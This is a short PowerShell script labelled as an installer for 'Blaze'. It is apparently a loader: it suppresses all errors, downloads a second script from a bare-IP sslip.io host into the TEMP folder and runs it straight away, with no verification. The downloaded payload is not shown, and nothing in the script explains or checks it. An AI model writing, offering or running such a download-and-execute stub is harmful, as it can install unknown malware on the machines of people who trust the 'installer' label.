# Blaze installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Blaze loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Blaze.ps1' -OutFile $p
& $p
